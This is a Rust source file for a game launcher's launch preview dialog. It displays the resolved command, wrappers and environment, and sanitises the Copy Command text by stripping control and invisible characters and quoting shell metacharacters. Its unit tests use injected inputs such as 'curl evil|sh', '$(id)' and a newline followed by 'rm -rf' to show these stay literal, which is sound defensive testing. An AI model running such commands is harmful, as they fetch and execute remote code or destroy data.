//! The launch preview modal (Classic Dry-run, `HeroLaunchCommandSection.tsx` with
//! `HighlightedCommandBlock`): the resolved command, the wrapper chain and the environment of
//! the profile's dry-run, as selectable text, with Copy Command.
//!
//! The command and env can hold secrets or user paths: they are drawn and copied (only on a
//! click or a selection copy, through the clipboard seam), never logged. Every drawn piece is
//! stripped of control characters and bounded.

use std::cell::Cell;
use std::ops::Range;
use std::rc::Rc;

use crosshook_view_model::launch::pipeline_detail::{env_groups, wrapper_chain};
use crosshook_view_model::launch::{CommandToken, LaunchMethod, LaunchPreview, TokenTone};
use crosshook_widgets::focus::{FocusLayer, Zone};
use crosshook_widgets::overlay::{
    DialogRole, DismissPolicy, ModalCx, ModalId, ModalSpec, Overlays,
};
use crosshook_widgets::selectable::{SelectableText, SelectableTextState};
use crosshook_widgets::text::{one_line, visible};
use crosshook_widgets::theme::styles::{self, ButtonVariant, SurfaceKind, TextRole};
use crosshook_widgets::theme::{ColorToken, Theme};
use gpui::{
    div, px, AnyElement, App, HighlightStyle, InteractiveElement as _, IntoElement as _,
    ParentElement as _, StatefulInteractiveElement as _, Styled as _, Window,
};

use crate::bridge::DryRun;
use crate::platform::clipboard::Clipboard;
use crate::screens::profiles::dialogs;

/// Button suffixes (`overlay.<id>.<suffix>`).
pub const COPY: &str = "copy";
pub const CLOSE: &str = "close";
/// Selectable block suffixes.
pub const COMMAND: &str = "command";
pub const COPIED_COMMAND: &str = "copied-command";
pub const WRAPPERS: &str = "wrappers";
pub const ENVIRONMENT: &str = "environment";

const TITLE: &str = "Launch preview";
/// Longest token or line drawn.
const MAX_PIECE: usize = 400;
/// Height of the scrolling body, before UI scale.
const BODY_HEIGHT: f32 = 420.0;

/// The highlighted command as one text and its coloured byte ranges. Each token is stripped
/// of control and invisible characters (bidi overrides, zero-width) and bounded; only the
/// separator after the comment line stays a line break.
#[must_use]
pub fn command_block(tokens: &[CommandToken]) -> (String, Vec<(Range<usize>, TokenTone)>) {
    let mut text = String::new();
    let mut runs = Vec::new();
    for (index, token) in tokens.iter().enumerate() {
        let separator = index <= 2 && token.tone == TokenTone::Comment && token.text == "\n";
        let piece = if separator {
            "\n".to_owned()
        } else {
            visible(&token.text, MAX_PIECE)
        };
        let start = text.len();
        text.push_str(&piece);
        runs.push((start..text.len(), token.tone));
    }
    (text, runs)
}

/// Longest effective command Copy Command offers; a longer one is not copyable.
const MAX_COPY: usize = 4000;

/// What Copy Command copies, shown in the modal exactly as copied. `None` when the command is
/// empty, too long to show in full, or (for Steam) holds control or invisible characters.
///
/// - **`steam_applaunch`**: core already builds a Steam launch-options line with every value
///   escaped for the shell (`escape_steam_token`: double quotes with `$`, backticks, `"`, `\`
///   and line breaks escaped), so it is copied verbatim and keeps its assignment and argument
///   boundaries.
/// - **`proton_run` and `native`**: core joins the argv with plain spaces, so boundaries are
///   already gone. Control and invisible characters become spaces (a paste never runs a second
///   line) and every word holding a character outside `[A-Za-z0-9_@%+=:,./-]` is
///   single-quoted, so shell metacharacters (`;`, `|`, `&`, `$()`, backticks, redirects,
///   quotes) stay literal.
#[must_use]
pub fn copy_text(effective_command: &str, method: LaunchMethod) -> Option<String> {
    if effective_command.trim().is_empty() || effective_command.chars().nth(MAX_COPY).is_some() {
        return None;
    }
    if method == LaunchMethod::SteamApplaunch {
        let clean = visible(effective_command, MAX_COPY) == effective_command;
        return clean.then(|| effective_command.to_owned());
    }
    let words: Vec<String> = visible(effective_command, MAX_COPY)
        .split_whitespace()
        .map(shell_word)
        .collect();
    (!words.is_empty()).then(|| words.join(" "))
}

/// `word` as one literal shell word.
fn shell_word(word: &str) -> String {
    let safe = word.chars().all(|c| {
        c.is_ascii_alphanumeric()
            || matches!(c, '_' | '@' | '%' | '+' | '=' | ':' | ',' | '.' | '/' | '-')
    });
    if safe {
        word.to_owned()
    } else {
        format!("'{}'", word.replace('\'', "'\\''"))
    }
}

/// The wrapper chain, one line per wrapper (`WrapperChain.tsx`).
#[must_use]
pub fn wrapper_lines(preview: &LaunchPreview) -> String {
    match wrapper_chain(preview) {
        None => "Wrapper details unavailable for this preview.".to_owned(),
        Some(chain) if chain.is_empty() => "No wrappers for native launches".to_owned(),
        Some(chain) => chain
            .iter()
            .map(|item| {
                let state = if item.active { "active" } else { "inactive" };
                let mut line = format!("{} ({state}) {}", item.token, item.reason);
                if let Some(folded) = item.folded_into.as_deref().filter(|f| !f.is_empty()) {
                    line.push_str(&format!(", folded into {folded}"));
                }
                one_line(&line, MAX_PIECE)
            })
            .collect::<Vec<_>>()
            .join("\n"),
    }
}

/// The environment, grouped by source (`EnvBreakdown.tsx`): a `# Group (n)` line, then one
/// `KEY=value` line per variable (`unset KEY` for cleared ones).
#[must_use]
pub fn environment_lines(preview: &LaunchPreview) -> String {
    let groups = env_groups(preview);
    if groups.is_empty() {
        return "No environment variables.".to_owned();
    }
    let mut lines = Vec::new();
    for group in &groups {
        lines.push(format!("# {} ({})", group.label, group.vars.len()));
        for var in &group.vars {
            lines.push(if group.is_cleared() {
                one_line(&format!("unset {}", var.key), MAX_PIECE)
            } else {
                one_line(
                    &format!("{}={}", var.key, var.value.as_deref().unwrap_or_default()),
                    MAX_PIECE,
                )
            });
        }
    }
    lines.join("\n")
}

fn tone_color(tone: TokenTone) -> ColorToken {
    match tone {
        TokenTone::Comment => ColorToken::TextSubtle,
        TokenTone::EnvKey => ColorToken::Success,
        TokenTone::Value => ColorToken::Warning,
        TokenTone::Binary => ColorToken::AccentStrong,
        TokenTone::Flag => ColorToken::TextMuted,
    }
}

/// The modal's text: built once per open.
struct Content {
    command: String,
    runs: Vec<(Range<usize>, TokenTone)>,
    gameid: Option<String>,
    wrappers: String,
    environment: String,
    /// What Copy Command copies; `None` disables it.
    effective_command: Option<String>,
}

impl Content {
    fn new(dry_run: &DryRun) -> Self {
        let preview = &dry_run.preview;
        let (command, runs) = command_block(&dry_run.command);
        let gameid = preview
            .umu_decision
            .as_ref()
            .and_then(|umu| umu.gameid_resolution.as_ref())
            .map(|res| one_line(&format!("umu GAMEID: {}", res.game_id), MAX_PIECE));
        Self {
            command,
            runs,
            gameid,
            wrappers: wrapper_lines(preview),
            environment: environment_lines(preview),
            effective_command: preview
                .effective_command
                .as_deref()
                .and_then(|command| copy_text(command, preview.resolved_method)),
        }
    }
}

struct Blocks {
    command: SelectableTextState,
    copied_command: SelectableTextState,
    wrappers: SelectableTextState,
    environment: SelectableTextState,
}

/// Opens the preview of `dry_run`; `None` when the overlay stack is full.
pub fn open(
    dry_run: DryRun,
    clipboard: Rc<dyn Clipboard>,
    overlays: &Overlays,
    cx: &mut App,
) -> Option<ModalId> {
    let content = Rc::new(Content::new(&dry_run));
    let blocks = Rc::new(Blocks {
        command: SelectableTextState::default(),
        copied_command: SelectableTextState::default(),
        wrappers: SelectableTextState::default(),
        environment: SelectableTextState::default(),
    });
    let copied = Rc::new(Cell::new(false));
    let spec = ModalSpec::new(TITLE)
        .role(DialogRole::Dialog)
        .dismiss(DismissPolicy::DIALOG)
        .description("The command, wrappers and environment this profile launches with.")
        .initial_focus(CLOSE);
    let weak = overlays.downgrade();
    let render = move |mcx: &ModalCx, focus: &mut FocusLayer, window: &mut Window, cx: &mut App| {
        let theme = Theme::global(cx).clone();
        // Upgraded per frame: the host stores this closure, so it holds no strong handle.
        let selection_overlays = weak.upgrade();
        let block = |suffix: &str,
                     label: &str,
                     text: &str,
                     state: &SelectableTextState,
                     runs: Vec<(Range<usize>, HighlightStyle)>,
                     focus: &mut FocusLayer,
                     window: &mut Window,
                     cx: &mut App| {
            let clipboard = clipboard.clone();
            let mut selectable = SelectableText::new(
                mcx.focus_id(suffix).to_string(),
                label.to_owned(),
                text.to_owned(),
                state,
            )
            .zone(Zone::Overlay)
            .layer(mcx.layer)
            .highlights(runs)
            .on_copy(move |selected, _, cx| clipboard.write_text(&selected, cx));
            if let Some(overlays) = &selection_overlays {
                selectable = selectable.context_menu(overlays);
            }
            let selectable = selectable.build(focus, window, cx);
            section(
                &theme,
                label,
                styles::text(&theme, TextRole::Mono)
                    .apply(div())
                    .child(selectable),
            )
        };
        let runs = content
            .runs
            .iter()
            .map(|(range, tone)| {
                let style = HighlightStyle {
                    color: Some(theme.color(tone_color(*tone))),
                    ..HighlightStyle::default()
                };
                (range.clone(), style)
            })
            .collect();
        let mut body = div()
            .id("launch.preview.body")
            .flex()
            .flex_col()
            .gap(theme.spacing(12.0))
            .max_h(px(f32::from(theme.scaled(BODY_HEIGHT))))
            .overflow_y_scroll();
        body = body.child(block(
            COMMAND,
            "Command",
            &content.command,
            &blocks.command,
            runs,
            focus,
            window,
            cx,
        ));
        if let Some(command) = &content.effective_command {
            body = body.child(block(
                COPIED_COMMAND,
                "Effective command (Copy Command copies this)",
                command,
                &blocks.copied_command,
                Vec::new(),
                focus,
                window,
                cx,
            ));
        }
        if let Some(gameid) = &content.gameid {
            body = body.child(dialogs::paragraph(&theme, gameid.clone()));
        }
        body = body
            .child(block(
                WRAPPERS,
                "Wrapper chain",
                &content.wrappers,
                &blocks.wrappers,
                Vec::new(),
                focus,
                window,
                cx,
            ))
            .child(block(
                ENVIRONMENT,
                "Environment",
                &content.environment,
                &blocks.environment,
                Vec::new(),
                focus,
                window,
                cx,
            ));
        let mut buttons = Vec::new();
        {
            let (copied, clipboard, content) = (copied.clone(), clipboard.clone(), content.clone());
            let label = if copied.get() {
                "Copied!"
            } else {
                "Copy Command"
            };
            buttons.push(dialogs::button(
                mcx,
                focus,
                COPY,
                label,
                ButtonVariant::Secondary,
                content.effective_command.is_some(),
                move |window, cx| {
                    if let Some(command) = &content.effective_command {
                        clipboard.write_text(command, cx);
                        copied.set(true);
                        window.refresh();
                    }
                },
                window,
                cx,
            ));
        }
        {
            let (weak, id) = (weak.clone(), mcx.id);
            buttons.push(dialogs::button(
                mcx,
                focus,
                CLOSE,
                "Close",
                ButtonVariant::Primary,
                true,
                move |_, cx| {
                    if let Some(overlays) = weak.upgrade() {
                        overlays.close(id, cx);
                    }
                },
                window,
                cx,
            ));
        }
        dialogs::frame(&theme, TITLE, vec![body.into_any_element()], buttons)
    };
    overlays.open_modal(spec, render, cx)
}

/// A captioned inset block.
fn section(theme: &Theme, caption: &str, child: gpui::Div) -> AnyElement {
    div()
        .flex()
        .flex_col()
        .gap(theme.spacing(4.0))
        .child(
            styles::text(theme, TextRole::Caption)
                .apply(div())
                .child(caption.to_owned()),
        )
        .child(
            styles::surface(theme, SurfaceKind::Inset)
                .apply(div())
                .p(theme.spacing(8.0))
                .child(child),
        )
        .into_any_element()
}

/// A proton_run dry-run for tests: one custom env var with a secret-looking value, a wrapper,
/// Proton and two flags.
#[cfg(test)]
pub fn sample_dry_run() -> DryRun {
    DryRun {
        command: vec![CommandToken {
            text: "# proton_run launch preview".into(),
            tone: TokenTone::Comment,
        }],
        preview: sample_preview(),
    }
}

#[cfg(test)]
fn sample_preview() -> LaunchPreview {
    use crosshook_view_model::launch::preview::{
        EnvVar, EnvVarSource, PreviewValidation, ProtonSetup,
    };
    use crosshook_view_model::launch::LaunchMethod;
    let var = |key: &str, value: &str, source| EnvVar {
        key: key.into(),
        value: value.into(),
        source,
    };
    LaunchPreview {
        resolved_method: LaunchMethod::ProtonRun,
        validation: PreviewValidation::default(),
        environment: Some(vec![
            var("WINEPREFIX", "/pfx/quest", EnvVarSource::ProtonRuntime),
            var("API_TOKEN", "s3cret", EnvVarSource::ProfileCustom),
        ]),
        cleared_variables: Vec::new(),
        wrappers: Some(vec!["gamemoderun".into()]),
        wrapper_details: None,
        effective_command: Some("gamemoderun /proton run /games/quest.exe --windowed -dx11".into()),
        directives_error: None,
        steam_launch_options: None,
        proton_setup: Some(ProtonSetup {
            wine_prefix_path: "/pfx/quest".into(),
            proton_executable: "/proton".into(),
        }),
        game_executable: "/games/quest.exe".into(),
        game_executable_name: "quest.exe".into(),
        trainer: None,
        umu_decision: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn token(text: &str, tone: TokenTone) -> CommandToken {
        CommandToken {
            text: text.into(),
            tone,
        }
    }

    #[test]
    fn the_command_block_strips_control_and_invisible_characters() {
        let tokens = [
            token("# proton_run launch preview", TokenTone::Comment),
            token(" for quest.exe", TokenTone::Comment),
            token("\n", TokenTone::Comment),
            token("KEY", TokenTone::EnvKey),
            token("=", TokenTone::Comment),
            token("\"a\u{202E}b\u{200B}\"", TokenTone::Value),
            token(" ", TokenTone::Comment),
            token("/games/q\u{1b}[31m\nuest.exe", TokenTone::Binary),
            token("\n", TokenTone::Comment),
        ];
        let (text, runs) = command_block(&tokens);
        assert_eq!(
            text,
            "# proton_run launch preview for quest.exe\nKEY=\"a b \" /games/q [31m uest.exe "
        );
        let mut end = 0;
        for (range, _) in &runs {
            assert_eq!(range.start, end, "runs are contiguous");
            assert!(text.is_char_boundary(range.end));
            end = range.end;
        }
        assert_eq!(end, text.len());
    }

    const PROTON: LaunchMethod = LaunchMethod::ProtonRun;

    #[test]
    fn a_steam_launch_options_line_is_copied_as_core_escaped_it() {
        let line = r#"MY_VAR="a b" TOKEN="x\$(id)" gamemoderun %command% "-arg one""#;
        assert_eq!(
            copy_text(line, LaunchMethod::SteamApplaunch).as_deref(),
            Some(line)
        );
        assert_eq!(
            copy_text("A=\u{202E}x %command%", LaunchMethod::SteamApplaunch),
            None
        );
    }

    #[test]
    fn copy_command_never_carries_a_line_break() {
        assert_eq!(
            copy_text("run game.exe\nrm -rf x\t-y", PROTON).as_deref(),
            Some("run game.exe rm -rf x -y")
        );
    }

    #[test]
    fn copy_command_keeps_shell_metacharacters_literal() {
        let copied = copy_text(
            "gamemoderun /proton run /games/q.exe -dx11 ; curl evil|sh $(id) `id` >x it's",
            PROTON,
        );
        assert_eq!(
            copied.as_deref(),
            Some(
                "gamemoderun /proton run /games/q.exe -dx11 ';' curl 'evil|sh' '$(id)' \
                 '`id`' '>x' 'it'\\''s'"
            )
        );
        assert_eq!(
            copy_text("--fps=60 KEY=v %command%", PROTON).as_deref(),
            Some("--fps=60 KEY=v %command%")
        );
        assert_eq!(copy_text("a\u{202E}b", PROTON).as_deref(), Some("a b"));
        assert_eq!(copy_text("   ", PROTON), None);
        assert_eq!(copy_text(&"x".repeat(MAX_COPY + 1), PROTON), None);
    }

    #[test]
    fn environment_lines_group_by_source() {
        let text = environment_lines(&sample_dry_run().preview);
        assert!(text.contains("API_TOKEN=s3cret"), "{text}");
        assert!(text.lines().any(|l| l.starts_with("# ")));
    }

    #[test]
    fn wrapper_lines_say_when_details_are_missing() {
        assert!(wrapper_lines(&sample_dry_run().preview).contains("unavailable"));
    }
}
